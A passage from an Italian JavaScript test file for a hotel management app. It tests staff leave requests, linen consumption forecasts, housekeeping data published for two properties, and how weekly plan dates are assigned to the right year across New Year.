  ok('pagina: più giorni solo per le ferie, in ordine e senza doppioni', [JSON.stringify(_richGiorniInvio({ giorno: '2026-12-21', altri: ['2026-12-23', '2026-12-22', '2026-12-21'], preferenza: 'GIORNO DI FERIE ANTICIPATO' })), JSON.stringify(_richGiorniInvio({ giorno: '2026-12-21', altri: ['2026-12-22'], preferenza: 'RIPOSO' }))].join(' '), '["2026-12-21","2026-12-22","2026-12-23"] ["2026-12-21"]');
  ok('pagina: la regola delle ferie è scritta', /Solo per le ferie puoi indicare più giorni/.test(h) && /Solo per le ferie puoi aggiungere altri giorni/.test(h), true);
  var gs0 = leggi('strumenti/richieste-foglio.gs');
  ok('script del foglio: più giorni solo per le ferie, una riga per giorno', /if \(lista\.length > 1 && !ferie\) return resp/.test(gs0) && /giorni\.forEach\(giorno => sh\.appendRow\(/.test(gs0), true);
  var elP = { nomi:['ROSSI MARIO'], reparti: ['Ricevimento'] };
  ok('pagina: si salta «Chi sei?» solo se nome, reparto ed email sono validi e ancora in elenco', [_richConosciuto({ nome: 'ROSSI MARIO', reparto: 'Ricevimento', email: 'm@r.it' }, elP), _richConosciuto({ nome: 'BIANCHI LUCA', reparto: 'Ricevimento', email: 'm@r.it' }, elP), _richConosciuto({ nome: 'ROSSI MARIO', reparto: '', email: 'm@r.it' }, elP), _richConosciuto({ nome: 'ROSSI MARIO', reparto: 'Ricevimento', email: 'x' }, elP)].join(), 'true,false,false,false');
  ok('pagina: guida Home giusta per iPhone e Android', [/Condividi/.test(_richHomeTesto('Mozilla/5.0 (iPhone; CPU iPhone OS 18_0)')), /tre puntini/.test(_richHomeTesto('Mozilla/5.0 (Linux; Android 14)')), /menu del browser/.test(_richHomeTesto('Mozilla/5.0 (Macintosh)'))].join(), 'true,true,true');
  ok('pagina: icona Compass per la schermata Home', /rel="apple-touch-icon" href="img\/compass-home-180\.png"/.test(h) && /rel="manifest" href="richieste\.webmanifest"/.test(h) && /compass-home-180\.png/.test(leggi('richieste.webmanifest')), true);
  ok('pagina: niente esito né richieste degli altri', !/accettat|rifiutat|RIFIUTATA|ACCETTATA/i.test(h.replace(/<!--[\s\S]*?-->/g, '')), true);
  var gs = leggi('strumenti/richieste-foglio.gs');
  ok('script del foglio: stessa regola del mercoledì della pagina', /d\.setDate\(d\.getDate\(\) \+ \(8 - g\) \+ \(g > 3 \? 7 : 0\)\)/.test(gs) && /d\.setDate\(d\.getDate\(\)\+\(8-g\)\+\(g>3\?7:0\)\)/.test(h), true);
  ok('script del foglio: colonne nell\'ordine del modulo, lettura di Compass invariata', /appendRow\(\[oggi, nome, reparto, oggi12, giorno, preferenza, motivazione, email\]\)/.test(gs) && /giornoRichiesto: fmt\(row\[4\]\)/.test(gs), true);
})();

// Consumi attesi dalle camere lavorate (QM, 10/12/2026): partenza = rifacimento completo; fermata
// con sigla = lenzuola e federe al 3°, 6°… giorno, asciugamani solo se a terra; RP/LIB/ND nessun cambio.
(function () {
  sez('Biancheria — consumi attesi dalle camere lavorate');
  var mese = {
    '2031-03-07': { P: [], F: [] },
    '2031-03-08': { P: [], F: [] },
    '2031-03-09': { P: ['Art 6'], F: ['Art 5'] },
    '2031-03-10': { P: ['Art 1', 'Art 2'], F: ['Art 5', 'Art 6', 'Art 7'], B: ['210'], BF: [] }
  };
  var r = _biaAttRighe();
  var gr = {}; gr['camere:' + r.indexOf('Art 1') + '_10'] = 'AM'; gr['camere:' + r.indexOf('Art 2') + '_10'] = 'AM';
  gr['camere:' + r.indexOf('Art 5') + '_10'] = 'LC'; gr['camere:' + r.indexOf('Art 6') + '_10'] = 'AM/LC'; gr['camere:' + r.indexOf('Art 7') + '_10'] = 'RP';
  gr['camere:' + r.indexOf('210') + '_10'] = 'TI';
  ok('righe dell\'Operativa: Art 8 in 12ª riga, Liborio in 33ª', r[11] + ' ' + r[32] + ' ' + r[22], 'Art 8 Liborio 201');
  var a = _biaConsumoAtteso('sa', '10/03/2031', mese, gr);
  ok('fermate: RP non conta', a.nP + ' ' + a.nF, '2 2');
  ok('partenze: lenzuola 4, federe 4–8, asciugamani 2–4, scendibagno 4 (Art 1 e 2 ne hanno 2)', JSON.stringify(a.e), '{"L":[4,4],"F":[4,8],"T":[2,4],"S":[4,4]}');
  var D = BIA_ATT_FERMATA.map(function (m) { return { m: m }; });
  var Q = function (o) { var q = _biaVuote(); for (var k in o) q[k] = o[k]; return q; };
  // 11/12/2026 (QM: «la regola non può essere ferrea»): in fermata ogni voce in media, qualunque sia il giorno.
  var lim = function (m) { return _biaAnomalieAttese('sa', '10/03/2031', Q({}), m, gr, D).out.map(function (x) { return x.k + x.lo + '-' + x.hi; }).join(); };
  var m4 = JSON.parse(JSON.stringify(mese)); m4['2031-03-08'].F = ['Art 5'];
  ok('fermate in media, il giorno di permanenza non conta: lenzuola 4 + 2 × 0,63, federe 4–8 + 2', lim(m4) + '|' + lim(mese), 'L5-6,F6-10,S5-6|L5-6,F6-10,S5-6');
  (function () {
    var mm = {}, gg = {}, st = [], rr = _biaAttRighe();
    for (var d = 11; d <= 18; d++) {
      mm['2031-03-' + d] = { P: ['Art 5'], F: ['Art 6', 'Art 7', 'Art 9'] };
      ['Art 5', 'Art 6', 'Art 7', 'Art 9'].forEach(function (c) { gg['camere:' + rr.indexOf(c) + '_' + d] = 'AM'; });
      st.push({ data: d + '/03/2031', q: Q({ 'Lenzuolo matrimoniale': d === 18 ? 1 : 5, 'Federa': 4 + (d % 2) }) });
    }
    var me = _biaAttMedie('sa', st, mm, gg);
    ok('media vera per fermata dai consumi registrati (giorno sotto le sole partenze escluso)', [me[0].m, me[0].giorni, me[0].vera, me[1].m].join(), '1,7,true,0.5');
    var poco = _biaAttMedie('sa', st.slice(0, 5), mm, gg);
    ok('meno di 7 giorni registrati: la media di partenza', [poco[0].m, poco[0].vera].join(), '0.63,false');
    ok('quota delle fermate lavorate: dal registro (3 su 3), di partenza 0,88', me.quota + ',' + poco.quota, '1,0.88');
    ok('le medie portano la taratura dei previsti (12/12/2026)', !!me.tara && me.tara.giorni === 8 && me[0].a != null, true);
  })();
  ok('scendibagno: 2 in Art 1, 2, 3; 1 nelle altre, quadruple comprese', ['Art 3', 'Art 5', 'Art 8', 'Art 4'].map(function (c) { return _biaAttPezzi('sa', c).S.join('-'); }).join(), '2-2,1-1,1-1,1-1');
  var base = { 'Lenzuolo matrimoniale': 6, 'Federa': 10, 'Telo doccia': 6, 'Asciugamano viso': 6, 'Asciugamano bidet': 5, 'Scendibagno': 4 };
  var F = function (o) { var q = Q(base); for (var k in o) q[k] = o[k]; return _biaAnomalieAttese('sa', '10/03/2031', q, mese, gr, D).out.map(function (x) { return x.k; }).join(','); };
  ok('un giorno in regola non si segnala', F({}), '');
  ok('lenzuola troppo poche si segnalano', F({ 'Lenzuolo matrimoniale': 0 }), 'L');
  ok('lenzuola troppe si segnalano (margine di 4)', F({ 'Lenzuolo matrimoniale': 8, 'Lenzuolo singolo': 3 }) + '|' + F({ 'Lenzuolo matrimoniale': 10 }), 'L|');
  ok('teli troppi si segnalano', F({ 'Telo doccia': 20 }), 'T');
  var m2 = JSON.parse(JSON.stringify(mese)); m2['2031-03-10'].P = ['Art 8', 'Art 4'];
  ok('quadrupla e tripla: il letto in più solo se usato', JSON.stringify(_biaConsumoAtteso('sa', '10/03/2031', m2, gr).e.L), '[4,8]');
  var m3 = JSON.parse(JSON.stringify(mese)); delete m3['2031-03-09'];
  ok('giorno di permanenza non noto: si controlla lo stesso', lim(m3), 'L5-6,F6-10,S5-6');
  ok('senza Operativa del giorno o senza camere nel registro non si controlla', [_biaConsumoAtteso('sa', '10/03/2031', mese, {}), _biaConsumoAtteso('sa', '10/03/2031', { '2031-03-10': { m: 2, a: 1 } }, gr), _biaConsumoAtteso('ar', '10/03/2031', mese, gr)].join(), ',,');
  ok('Boutique: B e BF, tripla 210 con 2–4 lenzuola', JSON.stringify(_biaConsumoAtteso('bh', '10/03/2031', mese, gr).e.L), '[2,4]');
  (function () {
    var salvato = localStorage.getItem(HK_MESE_KEY);
    try {
      localStorage.setItem(HK_MESE_KEY, '{}');
      _hkMeseRegistra({ stampato: '10/02/2032', giorni: [{ data: '10/02/2032', soulart: { partenze: [], fermate: [], cambi: [], arrivi: [] }, boutique: { partenze: ['201'], cambi: ['203'], fermate: ['205'], arrivi: [] } }] }, new Date(2032, 1, 10, 12));
      var g = _hkMeseGrezzo()['2032-02-10'];
      ok('registro: salva anche le camere del Boutique', g.B.join() + '|' + g.BF.join(), '201,203|205');
    } finally { if (salvato === null) localStorage.removeItem(HK_MESE_KEY); else localStorage.setItem(HK_MESE_KEY, salvato); }
  })();
  // Consumi previsti dal Piano del mattino (10/12/2026): medie vere, fermate al 3° giorno.
  var pv = { giorni: [
    { data: '09/03/2031', soulart: { partenze: ['Art 2'], fermate: [], cambi: [] } },
    { data: '10/03/2031', soulart: { partenze: ['Art 1'], cambi: ['Art 8'], fermate: ['Art 5'] }, liborio: { partenze: [], cambi: [], fermate: [] } },
    { data: '11/03/2031', soulart: { partenze: [], cambi: [], fermate: ['Art 5', 'Art 6'] } } ] };
  var mv = { '2031-03-07': { P: [], F: [] }, '2031-03-08': { P: [], F: [] }, '2031-03-09': { P: [], F: ['Art 5'] } };
  // 11/12/2026: fermate con la media vera dei cambi fatti finora (qui quelle di partenza), niente regola del 3° giorno.
  var D1 = D.slice(); D1.quota = 1;
  var pr = _biaPrevisti('sa', pv, mv, '2031-03-10', D1);
  ok('previsti: solo da oggi in poi', pr.map(function (x) { return x.data; }).join(), '10/03/2031,11/03/2031');
  ok('previsti: 2 partenze (una quadrupla) + 1 fermata in media', [pr[0].nP, pr[0].nF, pr[0].q.lenzuola, pr[0].q.federe, pr[0].q.viso, pr[0].q.scendibagno].join(), '2,1,5,9,5,4');
  ok('previsti: 2 fermate, ogni voce in media', [pr[1].q.lenzuola, pr[1].q.teli, pr[1].q.scendibagno].join(), '1,2,2');
  // 12/12/2026, QM: «usa ogni giorno i dati inseriti dei consumi per aggiustare il calcolo».
  // Giorni inventati: teli = 2,4 a partenza (la previsione ne mette 1,8 → a ≈ 1,33) + 1,5 a fermata.
  (function () {
    var cal = [], oggi = '2031-04-30';
    for (var d = 1; d <= 28; d++) {
      var nP = 4 + (d * 7) % 11, nF = 3 + (d * 5) % 9, iso = '2031-04-' + (d < 10 ? '0' : '') + d;
      var A = [1.9 * nP, 3.04 * nP, 1.8 * nP, 1.8 * nP, 1.85 * nP, nP];
      cal.push({ iso: iso, A: A, nF: nF, val: [1.9 * nP + 0.63 * nF, 3.04 * nP + nF, 2.4 * nP + 1.5 * nF, 1.8 * nP + 0.95 * nF, 1.85 * nP + 0.7 * nF, nP + 0.8 * nF] });
    }
    cal.push({ iso: '2031-04-29', A: [28.5, 45.6, 27, 27, 27.75, 15], nF: 6, val: [3, 51.6, 45, 32.7, 31.95, 19.8] });   // lenzuola scritte male
    var r = BIA_ATT_FERMATA.map(function (m) { return { m: m }; });
    _biaPrevTara(r, cal, oggi);
    // il punto di partenza pesa come 3 giorni: si avvicina al vero senza saltarci sopra
    ok('previsti imparano: teli a partenza ~×1,33 e ~1,5 a fermata', r[2].a > 1.25 && r[2].a < 1.36 && r[2].mp > 1.4 && r[2].mp < 1.65, true);
    ok('un giorno tipo (13 partenze, 7 fermate): teli 41, il vero è 42', Math.round(r[2].a * 1.8 * 13 + r[2].mp * 7), 41);
    ok('una voce già giusta resta com\'era', [r[3].a.toFixed(2), r[3].mp.toFixed(2)].join(), '1.00,0.95');
    ok('un giorno sotto la metà delle partenze non entra', r[0].a.toFixed(2), '1.00');
    ok('tara: quanti giorni e l\'ultimo', r.tara.giorni + ' ' + r.tara.ultimo, '29 2031-04-29');
    var poco = BIA_ATT_FERMATA.map(function (m) { return { m: m }; });
    _biaPrevTara(poco, cal.slice(0, 4), oggi);
    ok('meno di 5 giorni: il conto di prima', [poco[2].a, poco[2].mp].join(), '1,0.9');
    var D2 = r.slice(); D2.quota = 1;
    ok('la previsione usa quello che ha imparato (partenze e fermate)', _biaPrevisti('sa', pv, mv, '2031-03-10', D2).map(function (x) { return x.q.teli; }).join(), '6,3');
  })();
  var D5 = D.slice(); D5.quota = 0.5;
  ok('previsti: solo la quota di fermate che si lavora', _biaPrevisti('sa', pv, mv, '2031-03-10', D5)[1].q.teli, 1);
  ok('previsti: il riquadro sta in Previsionali (13/12/2026)', /_biaPannelloPrevisti\(_biaHotel\)/.test(String(biaRenderPrevisionali)) && /Consumi previsti nei prossimi giorni/.test(String(_biaPannelloPrevisti)), true);
  ok('Breakfast Sheet: nessun collegamento al vecchio foglio Google SoulArt, quello della Galleria resta', !/1paa1tH2iJtxcKIdU/.test(leggi('index.html') + leggi('app.js')) && /183VUUKx29_ahbc4SPgV46/.test(leggi('index.html')), true);
  ok('Upload Center: il riquadro SoulArt corregge solo l\'archivio colazioni, niente foglio Google né previsione', (function () { var h = String(bsheetHandle), i = h.indexOf("if(quale==='sa'){"), ramo = h.slice(i, h.indexOf('return;\n    }', i)); return i > 0 && /_bkfCorreggiDaPms\(pas\)/.test(ramo) && !/bkfSheetSync|bkfChartData/.test(h) && /id="bsheetBoxSa"/.test(leggi('index.html')) && /id="bsheetInSa"/.test(leggi('index.html')); })(), true);
  ok('Upload Center: la tessera Breakfast Sheet dipende solo dalla Galleria', /st\.ar/.test(String(_bsheetSlot)) && !/st\.sa/.test(String(_bsheetSlot)) && /id="bsheetBoxAr"/.test(leggi('index.html')), true);
  ok('grafico coperti SoulArt: da oggi, coperti = solo BB come nell\'app Breakfast', JSON.stringify(_bkfPuntiPren([{ label: 'Mar 29/12', data: '29/12/2026', adulti: 9, bambini: 0, noCol: 1 }, { label: 'Mer 30/12', data: '30/12/2026', adulti: 40, bambini: 2, noCol: 3 }, { label: 'Ven 01/01', data: '01/01/2027', adulti: 30, bambini: 0, noCol: 0 }], '2026-12-30')), JSON.stringify([{ label: 'Mer 30/12', v: 42, nc: 3, oggi: true }, { label: 'Ven 01/01', v: 30, nc: 0, oggi: false }]));
  ok('grafico coperti SoulArt: legge gli stessi dati dell\'app Breakfast e si ridisegna coi caricamenti', /_bkfPuntiPren\(bkfData,/.test(String(bkfRenderChart)) && /bkfRenderChart\(\)/.test(String(renderBkfDay)), true);
  ok('Breakfast Sheet: tolto «Aggiornamento giornaliero» del SoulArt, la Galleria resta', !/bkfSheet(UploadZone|FileInput|SyncBtn)|bkfSheetSync\(\)/.test(leggi('index.html')) && !/const SHEETS_URL=/.test(leggi('app.js')) && /id="bkfSheetARUploadZone"/.test(leggi('index.html')), true);
  ok('Breakfast Sheet: gruppi accanto al grafico, note operative solo nella Galleria', (function () { var h = leggi('index.html'), v = h.slice(h.indexOf('id="view-bkfsheet"'), h.indexOf('id="view-bkfsheetar"')), g = v.slice(v.lastIndexOf('class="grid-2-wide"')); return /id="bkfGroupsList"/.test(g) && /id="bkfChartBody"/.test(g) && !/bkfNotesList|Note operative/.test(v) && /id="bkfNotesListAR"/.test(h) && !/'bkfNotesList'/.test(String(bkfRenderNotes)); })(), true);
  ok('app.js porta lo stesso numero di versione che index.html chiede (cache di GitHub)', (function () { var i = leggi('index.html').match(/app\.js\?v=([\d-]+)/), a = leggi('app.js').match(/const QM_APPJS_V='([\d-]+)'/); return !!(i && a && i[1] === a[1]) && /typeof QM_APPJS_V/.test(leggi('index.html')); })(), true);
  // 10/12/2026: il riquadro usava esc(), che esiste solo dentro biaRender: in Compass non compariva.
  ok('previsti e avviso: solo funzioni globali (_esc, non esc)', [_biaPannelloPrevisti, _biaAvvisoAttesi, _biaPrevisti, _biaConsumoAtteso].some(function (f) { return /(^|[^_\w])esc\(/.test(String(f)); }), false);
  ok('previsti: il riquadro si disegna con un Piano', (function () { var vero = pianoData; try { pianoData = pv; return /<table class="inv5-tab hk5-tab bia-prev-tab">/.test(_biaPannelloPrevisti('sa')); } finally { pianoData = vero; } })(), true);
  ok('un errore del riquadro si dice, non sparisce', /catch\(e\)\{console\.error\('Consumi previsti:'/.test(String(biaRenderPrevisionali)), true);
  ok('l\'avviso sta sotto i consumi giornalieri e si clicca', /_biaAvvisoAttesi\(_biaHotel\)/.test(String(biaRender)) && /onclick="biaAvvisoAttesi\(\)"/.test(String(_biaAvvisoAttesi)), true);
})();


sez('Housekeeping Boutique senza codice: cosa va in pub_hkb (20/12/2026)');
(function () {
  var pd0 = pianoData, ad0 = arriviData, as0 = _appStatus;
  pianoData = { _ts: 5, giorni: [{ data: '20/12/2031', label: 'Sab 20/12', boutique: { partenze: ['201'], cambi: ['204'], fermate: ['210'], arrivi: ['207'] }, soulart: { partenze: ['Art 3'] } }] };
  arriviData = { arrivi: [{ camera: '204', nome: 'Mario Inventato', origine: 'Booking.com' }, { camera: 'Art 3', nome: 'Anna Finta', origine: 'Booking.com' }], fermate: [{ camera: '210', nome: 'Luca Prova', origine: 'Expedia' }], partenze: [] };
  _appStatus = { hkb: false };
  var d = _hkbDati(), j = JSON.stringify(d);
  ok('pub_hkb: le camere del Boutique del giorno', [d.giorni[0].partenze.join(), d.giorni[0].cambi.join(), d.giorni[0].fermate.join()].join('|'), '201|204|210');
  ok('pub_hkb: gli arrivi senza partenza (camere da controllare)', d.giorni[0].arrivi.join(), '207');
  ok('pub_hkb: nessun nome di ospite', /Inventato|Finta|Prova|nome/.test(j), false);
  ok('pub_hkb: niente camere di altre strutture', /Art 3/.test(j), false);
  ok('pub_hkb: Booking.com solo per le camere del Boutique', d.booking.join(), '204');
  ok('pub_hkb: porta l\'interruttore del Pannello App', d.spenta, true);
  _appStatus = {};
  ok('pub_hkb: interruttore non toccato = accesa', _hkbDati().spenta, false);
  // 21/12/2026: una postazione senza le Prenotazioni di oggi svuotava la B di Booking.com.
  var prec = { booking: ['210', 'art3'], bookingTs: 900 };
  arriviData._ts = 100;
  ok('pub_hkb: arrivi locali più vecchi → resta la B del cloud', _hkbDati(prec).booking.join(), '210');
  ok('pub_hkb: arrivi locali più nuovi → vale la B locale', (arriviData._ts = 1000, _hkbDati(prec).booking.join()), '204');
  var adx = arriviData; arriviData = null;
  ok('pub_hkb: senza arrivi locali non si svuota la B', _hkbDati(prec).booking.join(), '210');
  arriviData = adx;
  ok('pub_hkb: si rilegge il cloud prima di scrivere', /kv\/get\?key=pub_hkb[\s\S]*_hkbDati\(prec\)/.test(String(_hkbPubblica)), true);
  ok('pub_hkb: gli arrivi arrivati dal cloud ripubblicano', /bkfRoomInfoBuild\(\);\s*try\{_hkbPubblica\(\);\}/.test(leggi('app.js')), true);
  pianoData = pd0; arriviData = ad0; _appStatus = as0;
  var hb = leggi('housekeeper-boutique.html');
  ok('app Boutique: legge solo pub_hkb (senza codice le altre chiavi sono chiuse)', (hb.match(/key=[A-Za-z_']+/g) || []).join(), "key=pub_hkb',key='");
  ok('app Boutique: legge pub_hkb e nient\'altro', (hb.match(/fetchKVRaw\('([^']+)'\)/g) || []).join(), "fetchKVRaw('pub_hkb')");
  ok('app Boutique: partenze con arrivo separate da quelle senza arrivo', /roomSort\(cambi\)[^\n]*hkIco\('cambio'/.test(hb) && /Partenze con arrivo · \$\{cambi\.length\}/.test(hb) && /Partenze senza arrivo · \$\{partenze\.length\}/.test(hb), true);
  ok('app Boutique: arrivi senza partenza come «da controllare», in verde', /roomSort\(arrivi\)[^\n]*hk-chip ctrl/.test(hb) && /Da controllare \(arrivo senza partenza\)/.test(hb) && /arrivi:g\.arrivi\|\|\[\]/.test(hb), true);
  ok('app Boutique: il velo del codice non si mostra', /const HKB_SENZA_CODICE=true;/.test(hb) && /if\(_qmPass\|\|HKB_SENZA_CODICE\)return;/.test(hb), true);
})();

sez('Piano settimanale a cavallo di Capodanno: ogni giorno col suo anno (29/12/2026)');
(function () {
  function piano(stampa, date) {
    var it = [{ p: 1, y: 720, x: 20, s: stampa }];
    date.forEach(function (d, i) { it.push({ p: 1, y: 700, x: 300 + i * 60, s: ['Lun', 'Mar', 'Mer', 'Gio', 'Ven', 'Sab', 'Dom'][i] }, { p: 1, y: 688, x: 300 + i * 60, s: d }); });
    return parsePianoItems(it);
  }
  function date(P) { return P.giorni.map(function (g) { return g.data; }).join(); }
  var sett = ['28/12', '29/12', '30/12', '31/12', '1/1', '2/1', '3/1'];
  var giuste = '28/12/2026,29/12/2026,30/12/2026,31/12/2026,01/01/2027,02/01/2027,03/01/2027';
  ok('stampato a dicembre: gennaio e\' dell\'anno dopo', date(piano('29/12/2026', sett)), giuste);
  ok('stampato a gennaio: dicembre e\' dell\'anno prima', date(piano('02/01/2027', sett)), giuste);
  ok('una settimana normale non cambia', date(piano('15/06/2026', ['15/6', '16/6'])), '15/06/2026,16/06/2026');
  ok('il Piano gia\' salvato con l\'anno sbagliato si aggiusta', date(_pianoAnni({ stampato: '29/12/2026', giorni: [{ data: '31/12/2026' }, { data: '03/01/2026' }] })), '31/12/2026,03/01/2027');
  ok('senza data di stampa non si tocca', date(_pianoAnni({ stampato: '', giorni: [{ data: '03/01/2026' }] })), '03/01/2026');
  var scritto = [], kv0 = kvSet;
  kvSet = function (k, v) { scritto.push(k + '=' + v); return Promise.resolve(true); };
  try {
    var male = '{"stampato":"29/12/2026","giorni":[{"data":"03/01/2026"}],"_ts":5}', bene = male.replace('01/2026', '01/2027');
    _pianoRiparaCloud(bene, _pianoAnni(JSON.parse(bene)));
    ok('Piano giusto sul cloud: nessuna scrittura', scritto.length, 0);
    _pianoRiparaCloud(male, _pianoAnni(JSON.parse(male)));
    ok('Piano sbagliato sul cloud: riscritto una volta, cambia solo l\'anno', scritto.join('|'), 'qm_piano=' + bene);
  } finally { kvSet = kv0; }
  ok('la riparazione parte leggendo il cloud', /_pianoRiparaCloud\(j\.value,obj\);/.test(leggi('app.js')), true);
  ok('si aggiusta anche aprendo Compass e arrivando dal cloud', (leggi('app.js').match(/_pianoAnni\(JSON\.parse\(/g) || []).length, 2);
})();

sez('Housekeeping Galleria: camere della Galleria dal Piano settimanale (21/12/2026)');
(function () {
  // Piano finto: intestazione con due giorni, poi una riga per camera (numero / tipologia, valori).
  var it = [], y = 700;
  function riga(pezzi) { y -= 12; pezzi.forEach(function (q) { it.push({ p: 1, y: y, x: q[0], s: q[1] }); }); }
  riga([[300, 'Gio'], [360, 'Ven']]);
  riga([[300, '18/12'], [360, '19/12']]);
  riga([[20, 'Art 5'], [50, '/'], [60, 'AS'], [80, 'DLX'], [300, '-2'], [360, '=']]);
  riga([[20, '204'], [50, '/'], [60, 'BH'], [300, '+2']]);
  riga([[20, '101'], [50, '/'], [60, 'AR'], [80, 'DLX'], [300, '-2'], [305, '+2'], [360, '-2']]);
  riga([[20, '305'], [50, '/'], [60, 'AR'], [300, '=']]);
  riga([[20, '402'], [50, '/'], [60, 'AR'], [300, '+1']]);
  riga([[20, '003'], [50, '/'], [60, 'SB'], [300, '-1']]);
  riga([[20, '007'], [50, '/'], [60, 'SB'], [300, '-1']]);
  riga([[20, '210'], [50, '/'], [60, 'BH'], [80, '101'], [300, '=']]);
  var P = parsePianoItems(it), g0 = P.giorni[0].galleria;
  ok('Piano: camere della Galleria (cambio, fermata, arrivo, partenza)', [g0.cambi.join(), g0.fermate.join(), g0.arrivi.join(), g0.partenze.join()].join('|'), '101|305|402|003');
  ok('Piano: le altre strutture restano dove erano', [P.giorni[0].soulart.partenze.join(), P.giorni[0].boutique.arrivi.join(), P.giorni[0].boutique.fermate.join()].join('|'), 'Art 5|204|210');
  ok('Piano: 007 non è Santa Brigida, un numero dopo lo slash non è una camera', /007/.test(JSON.stringify(P.giorni)) || P.giorni[0].galleria.fermate.length !== 1, false);
  ok('Piano: secondo giorno della Galleria', P.giorni[1].galleria.partenze.join(), '101');
  var pd0 = pianoData, as0 = _appStatus, ad0 = arriviData;
  pianoData = P; _appStatus = { hkg: false };
  arriviData = { arrivi: [{ camera: '101', origine: 'Booking.com' }, { camera: '204', origine: 'Booking.com' }], fermate: [], partenze: [] };
  var d = _hkbDati();
  ok('pub_hkb: porta le camere della Galleria', d.giorni[0].galleria.cambi.join() + '|' + d.giorni[0].galleria.partenze.join(), '101|003');
  ok('pub_hkb: interruttore della Galleria separato da quello del Boutique', [d.spentaGal, d.spenta].join(), 'true,false');
  ok('pub_hkb: la B di Booking.com resta solo del Boutique', d.booking.join(), '204');
  pianoData = pd0; _appStatus = as0; arriviData = ad0;
  ok('Compass: le camere della Galleria non entrano nei conti delle pulizie', /mk\(\['soulart','boutique','liborio'\]\)/.test(leggi('app.js')), true);
  var hg = leggi('housekeeper-galleria.html');
  ok('app Galleria: legge pub_hkb e nient\'altro', (hg.match(/fetchKVRaw\('([^']+)'\)/g) || []).join() + ' ' + (hg.match(/key=[A-Za-z_']+/g) || []).join(), "fetchKVRaw('pub_hkb') key=pub_hkb',key='");
  ok('app Galleria: senza codice e col suo interruttore', /const HKB_SENZA_CODICE=true;/.test(hg) && /st\.spentaGal===true/.test(hg), true);
  ok('app Galleria: legge le camere da galleria, non quelle del Boutique', /const x=g\.galleria\|\|\{\}/.test(hg), true);
  ok('app Galleria: giorno scelto e copie locali sue', /hkb_day_idx|hkb_piano_cache/.test(hg), false);
  var grp = hg.slice(hg.indexOf('const HKG_GRUPPI='), hg.indexOf('function hkgFiltra'));
  var HG = new Function(grp + ';return HKG_GRUPPI;')();
  ok('app Galleria: totali in testa per Art Resort (100+300+400) e Santa Brigida', HG.map(function (g) { return !!g.ar; }).join() + '|' + (/<b>Art Resort<\/b>[\s\S]*tot\(true\)/.test(hg) && /<b>AS Santa Brigida<\/b>[\s\S]*tot\(false\)/.test(hg)), 'true,true,true,false|true');
  ok('app Galleria: i totali per struttura anche domani e dopodomani', /if\(pianoDay\)\{[\s\S]*?tot\(true\)[\s\S]*?tot\(false\)[\s\S]*?if\(k===0\)\{/.test(hg), true);
  ok('app Galleria: «Oggi» scritto come Domani e Dopodomani, senza badge', /hkg-giorno-t">\$\{nome\?`<b>\$\{nome\}<\/b>`/.test(hg) && !/hkg-giorno-t">[^\n]*today-badge/.test(hg), true);
  ok('app Galleria: gruppi 100 / 300 / 400 / Santa Brigida', ['104', '312', '401', '005'].map(function (r) { return HG.findIndex(function (g) { return g.ok(r); }); }).join(), '0,1,2,3');
})();

sez('Housekeeping Galleria: biancheria prevista coi consumi del SoulArt (21/12/2026)');
(function () {
  var b0 = _bia, am0 = _biaAttMedie, pd0 = pianoData;
  _bia = { consumi: [], giri: [] };
  ok('senza consumi caricati nessun numero inventato', _hkgCoef(), null);
  _bia = { consumi: [{ data: '01/12/2026' }], giri: [] };
  var md = [{ a: 1, m: 1 }, { a: 0.5, m: 2, mp: 1 }, { m: 1 }, { m: 1 }, { m: 1 }, { m: 0.5 }]; md.quota = 0.5;
  _biaAttMedie = function () { return md; };
  var c = _hkgCoef();
  ok('per partenza: medie BIA_PREV × correzione imparata', c.p.join(), '1.9,1.52,1.8,1.8,1.85,1');
  ok('per fermata: media in fermata (mp se c\'è) × quota lavorata', c.f.join(), '0.5,0.5,0.5,0.5,0.5,0.25');
  pianoData = { giorni: [{ data: '21/12/2026', label: 'x', boutique: {}, galleria: {} }] };
  ok('pub_hkb porta i consumi per la Galleria', JSON.stringify(_hkbDati().biaCoef), JSON.stringify(c));
  _bia = { consumi: [], giri: [] };
  ok('senza consumi locali restano quelli del cloud', JSON.stringify(_hkbDati({ biaCoef: { p: [1, 2, 3, 4, 5, 6], f: [1, 1, 1, 1, 1, 1] } }).biaCoef.p), '[1,2,3,4,5,6]');
  _bia = b0; _biaAttMedie = am0; pianoData = pd0;
  ok('si leggono i consumi prima di pubblicare, se mancano', /_qmLeggiArchivio\(BIA_KEY[\s\S]*_hkbDati\(prec\)/.test(String(_hkbPubblica)), true);
  var hg = leggi('housekeeper-galleria.html');
  var pz = hg.slice(hg.indexOf('function _hkIsoDi'), hg.indexOf('function _hkOggiIso')) + hg.slice(hg.indexOf('const HKG_PREV_STRUTTURE='), hg.indexOf('function hkgPrevisti'));
  var F = new Function(pz + ';return {S:HKG_PREV_STRUTTURE,P:hkgPeriodo};')();
  var per = function (iso, k) { var x = F.P(iso, F.S[k].giro); return x.giorni.join() + '>' + x.consegna; };
  ok('Art Resort, lunedì: martedì, poi consegna mercoledì', per('2026-12-21', 0), '2026-12-22>2026-12-23');
  ok('Santa Brigida, lunedì: consegna domani', per('2026-12-21', 1), '>2026-12-22');
  ok('Art Resort, venerdì: sabato e domenica, poi lunedì', per('2026-12-25', 0), '2026-12-26,2026-12-27>2026-12-28');
  var G = new Function(hg.slice(hg.indexOf('const HKG_MIN_PARTENZA='), hg.indexOf('\n', hg.indexOf('const HKG_MIN_PARTENZA='))) + hg.slice(hg.indexOf('function hkgPrevGiorno('), hg.indexOf('function hkgPrevisti')) + ';return hkgPrevGiorno;')();
  ok('previsione: 7 partenze = set completo (QM, 22/12/2026)', G(7, 0, [1, 1, 1, 1, 1, 1]).join(), '14,28,14,14,14,7');
  ok('previsione: le fermate aggiungono la media', G(2, 4, [0.5, 1, 0.8, 0.8, 0.7, 0.75]).join(), '6,12,7,7,7,5');
  ok('previsione: conta partenze con e senza arrivo', /hkContaPiano\([\s\S]*?hkgPrevGiorno\(c\.partenze,c\.fermate,coef\.f\)/.test(hg) && /partenze\|\|\[\]\)\.length\+\(s\.cambi/.test(hg), true);
  ok('app Galleria: il riquadro della biancheria è nella pagina', /html\+=hkgPrevisti\(\)/.test(hg) && /biaCoef:pub\.biaCoef/.test(hg), true);
})();

sez('Housekeeping Galleria: biancheria minima del giorno (22/12/2026)');
(function () {
  var hg = leggi('housekeeper-galleria.html');
